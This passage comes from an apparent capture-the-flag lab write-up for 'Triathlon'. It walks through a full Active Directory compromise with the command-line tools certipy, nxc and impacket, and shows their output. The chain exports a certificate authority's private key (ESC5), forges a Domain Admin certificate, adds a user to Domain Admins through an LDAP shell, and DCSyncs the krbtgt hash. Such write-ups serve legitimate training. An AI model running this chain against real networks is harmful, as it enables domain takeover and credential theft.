[*] DPAPI_SYSTEM
dpapi_machinekey:[REDACTED]
dpapi_userkey:[REDACTED]
[*] NL$KM
[REDACTED]
[*] Cleaning up...
[*] Stopping service RemoteRegistry
```

BloodHound showed that `j.reed_adm` was a member of Domain Admins — a high-value target.

![domain_admins](/assets/img/posts/triathlon/domain_admins.png)

The dump revealed a cached DCC2 hash for `j.reed_adm`, but DCC2 hashes are notoriously slow to crack and this one didn't fall.


## Domain Admin — ADCS ESC5

### ADCS Discovery

I enumerated ADCS and found that **SWIM-SRV** (the machine I already owned) was the PKI Enrollment Server running the `tri-CA` certificate authority.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc ldap hosts.txt -u 'm.pearson' -p '[REDACTED]' -M adcs
LDAP        10.1.7.165      389    RUN-SRV          [+] tri.lab\m.pearson:[REDACTED]
ADCS        10.1.7.165      389    RUN-SRV          [*] Starting LDAP search with search filter '(objectClass=pKIEnrollmentService)'
ADCS        10.1.7.165      389    RUN-SRV          Found PKI Enrollment Server: SWIM-SRV.tri.lab
ADCS        10.1.7.165      389    RUN-SRV          Found CN: tri-CA
Running nxc against 3 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

Certipy found no vulnerable certificate templates, but that didn't matter — this is an **ESC5** scenario. Since we're local admin on the CA server itself, we can export the CA's private key and forge certificates for any user.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ certipy find -u m.pearson -p '[REDACTED]' -dc-ip 10.1.7.165 -vulnerable -stdout
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
Certificate Authorities
  0
    CA Name                             : tri-CA
    DNS Name                            : SWIM-SRV.tri.lab
    Certificate Subject                 : CN=tri-CA, DC=tri, DC=lab
    Request Disposition                 : Issue
    Permissions
      Owner                             : TRI.LAB\Administrators
      Access Rights
        Enroll                          : TRI.LAB\Authenticated Users
Certificate Templates                   : [!] Could not find any certificate templates
```

### CA Private Key Extraction

I backed up the CA's certificate and private key from SWIM-SRV using Certipy.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ certipy ca -ca 'TRI-CA' -backup -u m.pearson -p '[REDACTED]' -dc-ip 10.1.7.165 -target SWIM-SRV.tri.lab -debug
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Creating new service for backup operation
[*] Creating backup
[*] Retrieving backup
[*] Got certificate and private key
[*] Backing up original PFX/P12 to 'pfx.p12'
[*] Saved certificate and private key to 'tri-CA.pfx'
[*] Wrote certificate and private key to 'tri-CA.pfx'
[*] Cleaning up
```

### Forging a Domain Admin Certificate

With the CA's private key in hand, I forged a certificate for `j.reed_adm` — the Domain Admin identified earlier in BloodHound.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ certipy forge -ca-pfx tri-CA.pfx -upn j.reed_adm@tri.lab
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Saving forged certificate and private key to 'j.reed_adm_forged.pfx'
[*] Wrote forged certificate and private key to 'j.reed_adm_forged.pfx'
```

### Authenticating with the Forged Certificate

PKINIT authentication failed with `KDC_ERROR_CLIENT_NOT_TRUSTED`, so I used the certificate to get an LDAP shell instead.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ certipy auth -pfx j.reed_adm_forged.pfx -dc-ip 10.1.7.165
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'j.reed_adm@tri.lab'
[*] Using principal: 'j.reed_adm@tri.lab'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERROR_CLIENT_NOT_TRUSTED(Reserved for PKINIT)
```

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ certipy auth -pfx j.reed_adm_forged.pfx -ldap-shell -dc-ip 10.1.7.165
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'j.reed_adm@tri.lab'
[*] Connecting to 'ldaps://10.1.7.165:636'
[*] Authenticated to '10.1.7.165' as: 'u:TRI\\j.reed_adm'
Type help for list of commands

# add_user_to_group m.pearson "Domain Admins"
Adding user: Morgan Pearson to group Domain Admins result: OK
```

### DCSync — krbtgt Hash

With `m.pearson` now in Domain Admins, I performed a DCSync to extract the `krbtgt` hash — the lab's objective.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ impacket-secretsdump m.pearson:'[REDACTED]'@10.1.7.165 -just-dc-user KRBTGT
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:[REDACTED]
krbtgt:aes128-cts-hmac-sha1-96:[REDACTED]
krbtgt:des-cbc-md5:[REDACTED]
[*] Cleaning up...
```


And that's it for Triathlon!
